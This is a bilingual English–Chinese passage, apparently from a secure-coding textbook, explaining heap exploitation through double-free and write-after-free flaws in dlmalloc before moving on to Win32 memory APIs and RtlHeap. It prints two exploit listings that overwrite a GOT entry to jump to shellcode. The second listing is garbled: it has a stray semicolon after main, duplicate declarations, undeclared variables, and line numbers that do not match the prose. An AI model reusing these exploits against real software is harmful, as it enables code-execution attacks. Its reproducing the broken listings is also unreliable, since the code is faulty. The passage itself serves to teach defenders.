

![](img/306ff08bf9633cc820247ee762b7c9da_127_0.png)

### Figure 4.13. Corrupted data structures after second call of free()
### 图 4.13. 第二次调用 free() 后的损坏数据结构

If the user requests a memory chunk of the same size as the self-referential chunk, the memory allocator will attempt to allocate a chunk from the same bin. Because the bin's forward pointer still references the chunk, it can be found and returned to the user. However, invoking the `unlink()` macro to remove the chunk from the bin leaves the pointers unchanged. Instead of the chunk being removed from the bin, the data structures remain exactly as they appeared in the figure before the memory allocation request. As a result, if additional requests are made to allocate a chunk of the same size, the same chunk is returned to the user over and over again. Once the data structures have been corrupted in this manner, `malloc()` can be exploited to execute arbitrary code.

如果用户请求与自引用块大小相同的内存块，内存分配器将尝试从同一桶中分配一个块。因为该桶的前向指针仍然引用该块，所以可以找到它并将其返回给用户。但是，调用 `unlink()` 宏从桶中移除该块会使指针保持不变。该块并未从桶中移除，数据结构保持与内存分配请求前图中所示完全相同。因此，如果提出额外请求分配相同大小的块，同一个块会一遍又一遍地返回给用户。一旦数据结构以这种方式损坏，`malloc()` 就可以被利用来执行任意代码。

### Example 4.16. Double-Free Exploit Code
### 示例 4.16. 双重释放漏洞利用代码

Click here to view code image
单击此处查看代码图像

```
static char *GOT_LOCATION = (char *)0x0804c98c;
static char shellcode[] =
    "\xeb\x0c\xc3jump12chars" // jump *
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
int main(void) {
    int size = sizeof(shellcode);
    char *first, *second, *third, *fourth;
    char *fifth, *sixth, *seventh;
    shellcode_location = malloc(size);
    strcpy(shellcode_location, shellcode);
    first = malloc(256);
    second = malloc(256);
    third = malloc(256);
    fourth = malloc(256);
    free(first);
    free(third);
    fifth = malloc(128);
    free(first);
    free(first); // double-free
    sixth = malloc(256);
    *((char **)(sixth+4)) = GOT_LOCATION-12;
    *((char **)(sixth+4)) = shellcode_location;
    seventh = malloc(256);
    strcpy(fifth, "something");
    return 0;
}
```

When first is initially freed (line 16), it is put into a cache bin rather than a regular one. Freeing the third chunk moves the first chunk to a regular bin. Allocating the second and fourth chunks prevents the third chunk from being consolidated. Allocating the fifth chunk on line 18 causes memory to be split off from the third chunk, and as a side effect, the first chunk is moved to a regular bin (its one chance to be reallocated from the cache bin has passed). Memory is now configured so that freeing the first chunk a second time (line 19) sets up the double-free vulnerability. When the sixth chunk is allocated on line 20, malloc() returns a pointer to the same chunk referenced by first. The GOT address of the strcpy() function (minus 12) and the shellcode location are copied into memory (lines 21–22); then the same memory chunk is allocated yet again as the seventh chunk on line 23. This time, when the chunk is allocated, the unlink() macro copies the address of the shellcode into the address of the strcpy() function in the global offset table (and overwrites a few bytes near the beginning of the shellcode). When strcpy() is called on line 24, control is transferred to the shellcode.

当 first 首次被释放（第 16 行）时，它被放入缓存桶而非普通桶。释放第三个块会将 first 块移动到普通桶。分配第二个和第四个块可防止第三个块被合并。第 18 行分配第五个块会导致内存从第三个块中分离出来，作为副作用，first 块被移动到普通桶（其从缓存桶重新分配的唯一机会已错过）。现在内存已配置好，以便第二次释放 first 块（第 19 行）设置双重释放漏洞。当第 20 行分配第六个块时，malloc() 返回指向 first 引用的同一块的指针。strcpy() 函数的 GOT 地址（减去 12）和 shellcode 位置被复制到内存中（第 21–22 行）；然后同一内存块在第 23 行再次作为第七个块被分配。这一次，当块被分配时，unlink() 宏将 shellcode 的地址复制到全局偏移表中 strcpy() 函数的地址处（并覆盖 shellcode 开头附近的几个字节）。当第 24 行调用 strcpy() 时，控制权转移到 shellcode。

These vulnerabilities are difficult to exploit because of the precise memory configuration required and because exploit details vary from one heap implementation to another. Although Example 4.16 combines elements of the vulnerable code with exploit code and addresses have been hard-coded, real-world examples of vulnerable code exist and have been successfully exploited. For example, servers that remain resident in memory and can be manipulated by successive calls are susceptible to these exploits.

这些漏洞难以利用，因为需要精确的内存配置，并且利用细节因堆实现而异。尽管示例 4.16 将易受攻击的代码与利用代码结合在一起，并且地址已被硬编码，但现实世界中存在易受攻击的代码示例，并且已被成功利用。例如，驻留在内存中并可通过连续调用进行操纵的服务器容易受到这些利用。

Most modern heap managers now implement safe unlinking, which indirectly solves the exploitability of double-frees by adding checks that ensure the invariants of a double-linked list. Checking these invariants before the unlinking process makes it possible to detect corruption of the data structures at the earliest opportunity [Microsoft 2009]. Nonetheless, double-frees must still be avoided.

大多数现代堆管理器现在实现了安全 unlink，通过添加确保双向链表不变式的检查，间接解决了双重释放的可利用性。在 unlink 过程之前检查这些不变式，可以在最早的机会检测数据结构的损坏 [Microsoft 2009]。尽管如此，仍必须避免双重释放。

## Writing to Freed Memory
## 写入已释放内存

Another common security flaw is to write to memory that has already been freed. Example 4.17 shows how writing to freed memory can lead to a vulnerability, using a program that is almost identical to the double-free exploit code from Example 4.16. However, instead of freeing the first chunk twice, this program simply writes to the first chunk on lines 18 and 19 after it has been freed on line 15. The setup is exactly the same as the double-free exploit. The call to malloc() on line 20 replaces the address of strcpy() with the address of the shellcode, and the call to strcpy() on line 21 invokes the shellcode.

另一个常见的安全缺陷是向已释放的内存写入数据。示例 4.17 展示了如何向已释放内存写入数据会导致漏洞，使用的程序与示例 4.16 中的双重释放漏洞利用代码几乎相同。但是，该程序不是两次释放第一个块，而是在第 15 行释放后，在第 18 行和第 19 行向第一个块写入数据。设置与双重释放漏洞利用完全相同。第 20 行对 malloc() 的调用将 strcpy() 的地址替换为 shellcode 的地址，第 21 行对 strcpy() 的调用触发 shellcode。

### Example 4.17. Overwriting Freed Memory Exploit
### 示例 4.17. 覆盖已释放内存漏洞利用

Click here to view code image
单击此处查看代码图像

```
01 static char *GOT_LOCATION = (char *)0x08048c98;
02 static char shellcode[] =
03 "\xeb\x0c\x31\xc0\xb0\x17\x31\xdb\xcd\x80"
04 "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
05 int main(void);
06 {
07 int *first = (int *)malloc(0x20);
08 char *first_location = shellcode;
09 char *first,*second,*third,*fourth,*fifth,*sixth;
10 shellcode_location = malloc(size);
11 strcpy(shellcode_location, shellcode);
12 first = malloc(256);
13 second = malloc(256);
14 third = malloc(256);
15 fourth = malloc(256);
16 free(first);
17 free(third);
18 fifth = malloc(128); // sets up initial conditions
19 *((char **)first+0) = GOT_LOCATION - 12;
20 *((char **)first+4) = shellcode_location;
21 sixth = malloc(256);
22 strcpy(fifth, "something");
23 return 0;
24 }
```

## RtlHeap
## RtlHeap

Applications developed using dlmalloc are not the only applications susceptible to heap-based vulnerabilities. Applications developed using Microsoft’s RtlHeap can also be susceptible to exploitation when the memory management API is used incorrectly.

使用 dlmalloc 开发的应用程序并非唯一容易受到基于堆的漏洞影响的应用程序。当内存管理 API 使用不当时，使用 Microsoft 的 RtlHeap 开发的应用程序也可能容易受到利用。

Figure 4.14 shows five sets of memory management APIs in Win32. Each was designed to be used independently of the others.

图 4.14 显示了 Win32 中的五组内存管理 API。每组都设计为独立于其他组使用。

![](img/306ff08bf9633cc820247ee762b7c9da_129_0.png)

Figure 4.14. Win32 memory management APIs (Source: [Kath 1993])
图 4.14. Win32 内存管理 API（来源：[Kath 1993]）

## Virtual Memory API
## 虚拟内存 API

Windows NT employs a page-based virtual memory system that uses 32-bit linear addressing. Internally, the system manages all memory in 4,096-byte segments called pages [Kath 1993]. Virtual memory management functions in Win32 allow you to directly manage virtual memory in Windows NT. Each process's user address space is divided into regions of memory that are either reserved, committed, or free virtual addresses. A region is a contiguous range of addresses in which the protection, type, and base allocation of each address is the same. Each region contains one or more pages of addresses that also carry protection and pagelock flag status bits. The virtual memory management functions provide capabilities for applications to alter the state of pages in the virtual address space. An application can change the type of memory from committed to reserved or change the protection from read-write to read-only to prevent access to a region of addresses. An application can lock a page into the working set for a process to minimize paging for a critical page of memory. The virtual memory functions are low-level functions that are relatively fast but lack many high-level features.

Windows NT 采用基于页的虚拟内存系统，使用 32 位线性寻址。在内部，系统将所有内存管理为称为页的 4,096 字节段 [Kath 1993]。Win32 中的虚拟内存管理函数允许您直接管理 Windows NT 中的虚拟内存。每个进程的用户地址空间被分为保留、提交或空闲虚拟地址的内存区域。区域是一组连续的地址范围，其中每个地址的保护、类型和基础分配相同。每个区域包含一个或多个页的地址，这些地址还携带保护和页锁定标志状态位。虚拟内存管理函数为应用程序提供了更改虚拟地址空间中页状态的功能。应用程序可以将内存类型从提交更改为保留，或将保护从读写更改为只读，以防止访问一组地址。应用程序可以将页锁定到进程的工作集中，以尽量减少关键内存页的分页。虚拟内存函数是低级函数，速度相对较快，但缺乏许多高级功能。

## Heap Memory API
## 堆内存 API

The Heap Memory API allows you to create multiple dynamic heaps by calling HeapCreate(). You must specify the maximum size of the heap so that the function knows how much address space to reserve. The HeapCreate() function returns a unique handle to identify each heap. Every process has a default heap. The Win32 subsystem uses the default heap for all global and local memory management functions, and the C runtime (CRT) library uses the default heap for supporting malloc functions. The GetProcessHeap() function returns the handle of the default heap.

堆内存 API 允许您通过调用 HeapCreate() 创建多个动态堆。您必须指定堆的最大大小，以便函数知道要保留多少地址空间。HeapCreate() 函数返回一个唯一句柄来标识每个堆。每个进程都有一个默认堆。Win32 子系统使用默认堆来执行所有全局和本地内存管理函数，C 运行库 (CRT) 使用默认堆来支持 malloc 函数。GetProcessHeap() 函数返回默认堆的句柄。

## Local, Global Memory API
## 本地、全局内存 API

The local and global memory management functions exist in Win32 for backward compatibility with Windows version 3.1. Windows memory management does not provide separate local and global heaps.

本地和全局内存管理函数存在于 Win32 中，以与 Windows 3.1 版本保持向后兼容性。Windows 内存管理不提供单独的本地和全局堆。

## CRT Memory Functions
## CRT 内存函数

Managing memory in Windows before Win32 involved much fear and uncertainty about using the CRT library. The CRT library in Win32 is implemented using the same default heap manager as the global and local memory management functions and can be safely used for managing heap memory—particularly when portability is a concern.

在 Win32 之前，在 Windows 中管理内存涉及对使用 CRT 库的许多担忧和不确定性。Win32 中的 CRT 库使用与全局和本地内存管理函数相同的默认堆管理器实现，可以安全地用于管理堆内存——特别是在可移植性是一个问题时。

## Memory-Mapped File API
## 内存映射文件 API

Memory-mapped files permit an application to map its virtual address space directly to a file on disk. Once a file is memory mapped, accessing its content is reduced to dereferencing a pointer.

内存映射文件允许应用程序将其虚拟地址空间直接映射到磁盘上的文件。一旦文件被内存映射，访问其内容就归结为解引用指针。

## RtlHeap Data Structures
## RtlHeap 数据结构

RtlHeap is the memory manager on Windows operating systems. RtlHeap uses the virtual memory API and implements the higher-level local, global, and CRT memory functions. RtlHeap is at the heart of most application-level dynamic memory management on Windows operating systems. However, like most software, RtlHeap is constantly evolving, so different Windows versions often have different RtlHeap implementations that behave somewhat differently. As a result, developers need to code Windows applications assuming the least secure RtlHeap implementation among target platforms. To understand how misuse of memory management APIs can result in software vulnerabilities, it is necessary to understand some of the internal data structures used to support dynamic memory management in Win32, including the process environment block, free lists, look-aside lists, and memory chunk structures.

RtlHeap 是 Windows 操作系统上的内存管理器。RtlHeap 使用虚拟内存 API 并实现更高级别的本地、全局和 CRT 内存函数。RtlHeap 是 Windows 操作系统上大多数应用程序级动态内存管理的核心。然而，像大多数软件一样，RtlHeap 在不断发展，因此不同的 Windows 版本通常具有行为略有不同的不同 RtlHeap 实现。因此，开发人员需要在编写 Windows 应用程序时，假设目标平台中最不安全的 RtlHeap 实现。要了解内存管理 API 的误用如何导致软件漏洞，有必要了解用于支持 Win32 中动态内存管理的一些内部数据结构，包括进程环境块、空闲链表、查侧链表和内存块结构。

## Process Environment Block
## 进程环境块

Information about RtlHeap data structures is stored in the process environment block (PEB). The PEB structure maintains

关于 RtlHeap 数据结构的信息存储在进程环境块 (PEB) 中。PEB 结构维护

